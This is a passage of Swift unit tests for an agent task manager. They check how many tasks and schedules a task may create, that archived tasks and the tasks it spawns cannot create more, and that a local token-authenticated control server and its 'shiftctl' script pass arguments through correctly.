        XCTAssertEqual(plan.createdBy, parent)
        XCTAssertEqual(plan.projectID, project.id)
        XCTAssertTrue(reply.text.contains(plan.id.uuidString), reply.text)

        reply = await taskRun(parent, "create", "Bump the version")
        XCTAssertTrue(reply.ok, reply.text)
        let child = try XCTUnwrap(model.tasks.first { $0.id != parent })
        XCTAssertEqual(child.createdBy, parent)
        XCTAssertNil(child.chatID, "a task's task doesn't wake the chat")

        reply = await taskRun(parent, "schedule", "create", #"{"prompt": "Again", "timing": {"start": "2030-01-07T09:00"}}"#)
        XCTAssertTrue(reply.ok, reply.text)
        XCTAssertEqual(model.schedules.first?.createdBy, parent)
        XCTAssertEqual(model.task(parent)?.createdCount, 3)

        // Nothing else the chat can do.
        reply = await taskRun(parent, "merge", "\(child.id)")
        XCTAssertFalse(reply.ok)
        reply = await taskRun(parent, "schedule", "delete", "x")
        XCTAssertFalse(reply.ok)
        reply = await taskRun(parent, "help")
        XCTAssertTrue(reply.ok && reply.text.contains("plan \"<idea>\""), reply.text)
    }

    func testATaskCreatesAtMostTen() async throws {
        let parent = try XCTUnwrap(model.createTask(projectID: project.id, prompt: "Check Linear"))
        for number in 1...10 {
            let reply = await taskRun(parent, "plan", "Issue \(number)")
            XCTAssertTrue(reply.ok, reply.text)
        }
        let reply = await taskRun(parent, "create", "One more")
        XCTAssertFalse(reply.ok)
        XCTAssertTrue(reply.text.contains("10"), reply.text)
        XCTAssertEqual(model.tasks.count, 1)
    }

    func testWhatATaskCreatedCantCreateMore() async throws {
        let parent = try XCTUnwrap(model.createTask(projectID: project.id, prompt: "Check Linear"))
        _ = await taskRun(parent, "create", "Child")
        let child = try XCTUnwrap(model.tasks.first { $0.id != parent }).id
        let reply = await taskRun(child, "plan", "Grandchild")
        XCTAssertFalse(reply.ok)
        XCTAssertTrue(model.plans.isEmpty)

        // Nor the runs of a schedule a task created.
        _ = await taskRun(parent, "schedule", "create", #"{"prompt": "Run", "timing": {"start": "2030-01-07T09:00"}}"#)
        let run = try XCTUnwrap(model.runScheduleNow(try XCTUnwrap(model.schedules.first).id))
        XCTAssertEqual(model.task(run)?.createdBy, parent)
    }

    func testAClosedTaskCantCreate() async throws {
        let id = try XCTUnwrap(model.createTask(projectID: project.id, prompt: "Check Linear"))
        model.update(id) { $0.status = .archived }
        let reply = await taskRun(id, "plan", "Idea")
        XCTAssertFalse(reply.ok)
        XCTAssertTrue(model.plans.isEmpty)
    }

    func testTheChatsAgentGetsAccessOnlyWithAServer() async {
        await startChat()
        XCTAssertNil(claude.requests[0].environment["SHIFT_ACCESS"])
    }
}

/// The real thing: the installed script, curl and the listener.
final class ControlServerTests: XCTestCase {
    func testShiftctlReachesTheHandlerAndFailsWhenRefused() async throws {
        let temp = FileManager.default.temporaryDirectory.appendingPathComponent("shift-ctl-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: temp) }
        let script = temp.appendingPathComponent("bin/shiftctl")
        let server = ControlServer(script: script)
        let port = await server.start { token, arguments in
            ControlReply(ok: token == "secret" && arguments.first != "no", text: "\(token)|\(arguments.joined(separator: "|"))")
        }
        let url = "http://127.0.0.1:\(try XCTUnwrap(port))"

        func shiftctl(_ arguments: [String], access: String = "secret") throws -> (status: Int32, output: String) {
            let process = Process()
            process.executableURL = script
            process.arguments = arguments
            process.environment = ["PATH": "/usr/bin:/bin", "SHIFT_URL": url, "SHIFT_ACCESS": access]
            let out = Pipe()
            process.standardOutput = out
            process.standardError = out
            try process.run()
            let data = out.fileHandleForReading.readDataToEndOfFile()
            process.waitUntilExit()
            return (process.terminationStatus, String(decoding: data, as: UTF8.self))
        }

        // Spaces, new lines, quotes and non-ASCII survive, and an empty argument stays one.
        let prompt = "Two\nlines with “quotes” & 'more' = é"
        var result = try shiftctl(["create", prompt, ""])
        XCTAssertEqual(result.status, 0, result.output)
        XCTAssertEqual(result.output, "secret|create|\(prompt)|\n")

        result = try shiftctl([])
        XCTAssertEqual(result.output, "secret|\n")

        result = try shiftctl(["no"])
        XCTAssertNotEqual(result.status, 0)
        XCTAssertTrue(result.output.contains("secret|no"), result.output)

        result = try shiftctl(["tasks"], access: "wrong")
        XCTAssertNotEqual(result.status, 0)

        // Bigger than one read.
        result = try shiftctl(["create", String(repeating: "x", count: 300_000)])
        XCTAssertEqual(result.status, 0)
        XCTAssertEqual(result.output.count, 300_000 + "secret|create|\n".count)
    }

    func testPartialRequestsWait() {
        let head = "POST / HTTP/1.1\r\nAuthorization: Bearer t\r\nContent-Length: 4\r\n\r\n"
        XCTAssertNil(ControlServer.parse(Data(head.utf8)))
        let parsed = ControlServer.parse(Data(head.utf8) + Data([0x61, 0, 0x62, 0]))
        XCTAssertEqual(parsed?.token, "t")
        XCTAssertEqual(parsed?.arguments, ["a", "b"])
    }
}
